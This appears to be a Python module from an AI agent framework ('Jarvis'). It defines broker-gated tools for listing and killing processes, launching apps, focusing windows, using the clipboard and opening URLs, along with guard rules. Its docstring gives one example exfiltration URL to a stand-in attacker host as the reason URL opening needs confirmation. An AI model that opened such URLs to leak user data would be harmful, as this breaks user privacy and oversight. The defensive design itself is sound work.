"""Processes, applications, clipboard and system control.

All of it goes through `osadapter`, so this module contains no `sys.platform`
branch. What it does contain is the judgement about *which* of these verbs is
dangerous and why, because that is policy-adjacent and belongs next to the
tools rather than inside a platform adapter.

## Three things that are refused regardless of tier

**Killing a process Jarvis depends on.** `process.kill` refuses this process,
its parents, and pid 1. A model that kills its own host produces a turn that
never reports back and an audit record that never gets written — the kill
would be the last thing in the log, and the reason would not be in it.

**Launching an arbitrary executable.** `app.launch` takes an application
*name*, or a file path that the broker has already checked against the roots.
It does not take an arbitrary path to a binary. Launching
`/tmp/downloaded.app` is `shell.run` with extra steps, and `shell.run` is
confirm-tier for reasons the README spends a paragraph on.

**Opening a URL silently.** `system.open_url` is confirm-tier and taints
nothing by itself — but a URL is an outbound channel, and
`https://evil.example/?notes=<contents>` is exfiltration wearing a link. It
is listed in the approval prompt in full, which is the only defence that
actually works here.
"""

from __future__ import annotations

import os
from typing import Any

from jarvis.broker import Broker, Grant
from jarvis.osadapter import Unsupported, current
from jarvis.provenance import Channel
from jarvis.servers.base import ToolServer

MAX_PROCESSES = 300


def _psutil():
    try:
        import psutil
    except ImportError:  # pragma: no cover - declared in pyproject
        raise Unsupported("process inspection (psutil is not installed)") from None
    return psutil


def protected_pids() -> set[int]:
    """Processes `process.kill` will not touch.

    This process, every ancestor of it, and pid 1. Killing an ancestor takes
    Jarvis down mid-turn, which means the audit record for the kill is the
    last thing written and the reason for it never is.
    """
    protected = {0, 1, os.getpid()}
    try:
        psutil = _psutil()
        process = psutil.Process(os.getpid())
        for parent in process.parents():
            protected.add(parent.pid)
    except Exception:  # noqa: BLE001 - a missing ancestor is not a failure
        protected.add(os.getppid())
    return protected


def build(broker: Broker) -> ToolServer:
    server = ToolServer("osctl", broker)
    adapter = current()

    # -- processes --------------------------------------------------------

    @server.tool(
        "process.list",
        channel=Channel.TOOL_RESULT,
        description="List running processes with pid, name, CPU and memory.",
        schema={"type": "object",
                "properties": {"filter": {"type": "string",
                                          "description": "substring of the name"}}},
    )
    def process_list(grant: Grant) -> str:
        args = grant.consume()
        psutil = _psutil()
        needle = str(args.get("filter") or "").casefold()
        rows = []
        for proc in psutil.process_iter(["pid", "name", "memory_info"]):
            try:
                info = proc.info
                name = info.get("name") or "?"
                if needle and needle not in name.casefold():
                    continue
                memory = info.get("memory_info")
                megabytes = (memory.rss / 1_048_576) if memory else 0
                rows.append(f"{info['pid']:>7}  {megabytes:7.1f} MB  {name}")
            except (psutil.NoSuchProcess, psutil.AccessDenied):
                continue
            if len(rows) >= MAX_PROCESSES:
                rows.append(f"… stopped at {MAX_PROCESSES}")
                break
        return "\n".join(["    PID        MEM  NAME", *rows]) if rows else "no matches"

    @server.tool(
        "process.inspect",
        channel=Channel.TOOL_RESULT,
        description="Details of one process by pid.",
        schema={"type": "object", "properties": {"pid": {"type": "integer"}},
                "required": ["pid"]},
    )
    def process_inspect(grant: Grant) -> str:
        args = grant.consume()
        psutil = _psutil()
        try:
            proc = psutil.Process(int(args["pid"]))
            with proc.oneshot():
                return "\n".join([
                    f"pid     {proc.pid}",
                    f"name    {proc.name()}",
                    f"status  {proc.status()}",
                    f"started {proc.create_time():.0f}",
                    f"cmdline {' '.join(proc.cmdline())[:400]}",
                    f"memory  {proc.memory_info().rss / 1_048_576:.1f} MB",
                ])
        except psutil.NoSuchProcess:
            return f"no process with pid {args['pid']}"
        except psutil.AccessDenied:
            return f"access denied inspecting pid {args['pid']}"

    @server.tool(
        "process.kill",
        channel=Channel.TOOL_RESULT,
        writes=True,
        description="Terminate a process by pid. Refuses Jarvis's own tree.",
        schema={"type": "object",
                "properties": {"pid": {"type": "integer"},
                               "force": {"type": "boolean"}},
                "required": ["pid"]},
    )
    def process_kill(grant: Grant) -> str:
        args = grant.consume()
        psutil = _psutil()
        pid = int(args["pid"])
        if pid in protected_pids():
            return (f"refused: pid {pid} is Jarvis itself or one of its "
                    f"parents. Killing it would end the turn before the "
                    f"reason could be written to the audit log.")
        try:
            proc = psutil.Process(pid)
            name = proc.name()
            proc.kill() if args.get("force") else proc.terminate()
            proc.wait(timeout=5)
            return f"{'killed' if args.get('force') else 'terminated'} {name} ({pid})"
        except psutil.NoSuchProcess:
            return f"no process with pid {pid}"
        except psutil.AccessDenied:
            return f"access denied: pid {pid} belongs to another user"
        except psutil.TimeoutExpired:
            return f"pid {pid} did not exit within 5s; retry with force"

    # -- applications -----------------------------------------------------

    @server.tool(
        "app.launch",
        channel=Channel.TOOL_RESULT,
        path_args=("path",),
        writes=True,
        description=("Launch an installed application by name, or open a file "
                     "inside a declared root with its default application."),
        schema={"type": "object",
                "properties": {"name": {"type": "string"},
                               "path": {"type": "string"}}},
    )
    def app_launch(grant: Grant) -> str:
        args = grant.consume()
        if args.get("path"):
            # Checked by the broker because it is declared in path_args, so
            # this is a file inside the roots and not an arbitrary binary.
            return adapter.open_path(str(grant.facts("path").resolved))
        name = str(args.get("name") or "").strip()
        if not name:
            return "refused: give either `name` (an application) or `path` (a file)"
        if os.sep in name or (os.altsep and os.altsep in name):
            return ("refused: `name` is an application name, not a path. A "
                    "path to an executable is shell.run with extra steps; use "
                    "`path` for a file inside the roots.")
        return adapter.launch_app(name)

    @server.tool(
        "app.quit",
        channel=Channel.TOOL_RESULT,
        writes=True,
        description="Ask an application to quit.",
        schema={"type": "object", "properties": {"name": {"type": "string"}},
                "required": ["name"]},
    )
    def app_quit(grant: Grant) -> str:
        args = grant.consume()
        return adapter.quit_app(str(args["name"]))

    @server.tool(
        "app.list",
        channel=Channel.TOOL_RESULT,
        description="List applications with a visible window.",
        schema={"type": "object", "properties": {}},
    )
    def app_list(grant: Grant) -> str:
        grant.consume()
        return "\n".join(adapter.running_apps()) or "none"

    @server.tool(
        "window.list",
        channel=Channel.TOOL_RESULT,
        description="List open windows with their handles and bounds.",
        schema={"type": "object", "properties": {}},
    )
    def window_list(grant: Grant) -> str:
        grant.consume()
        windows = adapter.list_windows()
        return "\n".join(w.describe() for w in windows) or "no windows"

    @server.tool(
        "window.focus",
        channel=Channel.TOOL_RESULT,
        writes=True,
        description="Bring a window to the front by its handle from window.list.",
        schema={"type": "object", "properties": {"handle": {"type": "string"}},
                "required": ["handle"]},
    )
    def window_focus(grant: Grant) -> str:
        args = grant.consume()
        return adapter.focus_window(str(args["handle"]))

    # -- clipboard and system ---------------------------------------------

    @server.tool(
        "clipboard.read",
        channel=Channel.TOOL_RESULT,
        description="Read the system clipboard.",
        schema={"type": "object", "properties": {}},
    )
    def clipboard_read(grant: Grant) -> str:
        grant.consume()
        # Ingested like any other observation: whatever was copied last could
        # be from anywhere, including a web page.
        return adapter.clipboard_read() or "(clipboard is empty)"

    @server.tool(
        "clipboard.write",
        channel=Channel.TOOL_RESULT,
        writes=True,
        description="Replace the system clipboard contents.",
        schema={"type": "object", "properties": {"text": {"type": "string"}},
                "required": ["text"]},
    )
    def clipboard_write(grant: Grant) -> str:
        args = grant.consume()
        return adapter.clipboard_write(str(args["text"]))

    @server.tool(
        "system.info",
        channel=Channel.TOOL_RESULT,
        description="CPU, memory, disk and battery.",
        schema={"type": "object", "properties": {}},
    )
    def system_info(grant: Grant) -> str:
        grant.consume()
        psutil = _psutil()
        lines = [f"platform  {adapter.info().get('platform', '?')}",
                 f"cpu       {psutil.cpu_percent(interval=0.1):.0f}% "
                 f"over {psutil.cpu_count()} cores"]
        memory = psutil.virtual_memory()
        lines.append(f"memory    {memory.percent:.0f}% of "
                     f"{memory.total / 1_073_741_824:.1f} GB")
        disk = psutil.disk_usage(os.path.abspath(os.sep))
        lines.append(f"disk      {disk.percent:.0f}% of "
                     f"{disk.total / 1_073_741_824:.0f} GB")
        battery = getattr(psutil, "sensors_battery", lambda: None)()
        if battery is not None:
            lines.append(f"battery   {battery.percent:.0f}%"
                         f"{' charging' if battery.power_plugged else ''}")
        return "\n".join(lines)

    @server.tool(
        "system.notify",
        channel=Channel.TOOL_RESULT,
        writes=True,
        description="Show a native OS notification.",
        schema={"type": "object",
                "properties": {"title": {"type": "string"},
                               "body": {"type": "string"}},
                "required": ["title", "body"]},
    )
    def system_notify(grant: Grant) -> str:
        args = grant.consume()
        return adapter.notify(str(args["title"]), str(args["body"]))

    @server.tool(
        "system.open_url",
        channel=Channel.TOOL_RESULT,
        writes=True,
        description="Open a URL in the default browser.",
        schema={"type": "object", "properties": {"url": {"type": "string"}},
                "required": ["url"]},
    )
    def system_open_url(grant: Grant) -> str:
        args = grant.consume()
        url = str(args["url"]).strip()
        scheme = url.split(":", 1)[0].casefold()
        if scheme not in ("http", "https"):
            # `file:` would reach outside the roots without passing a single
            # path check, and `javascript:` is a different category entirely.
            return (f"refused: only http and https URLs may be opened, got "
                    f"{scheme or 'no'} scheme")
        return adapter.open_path(url)

    return server
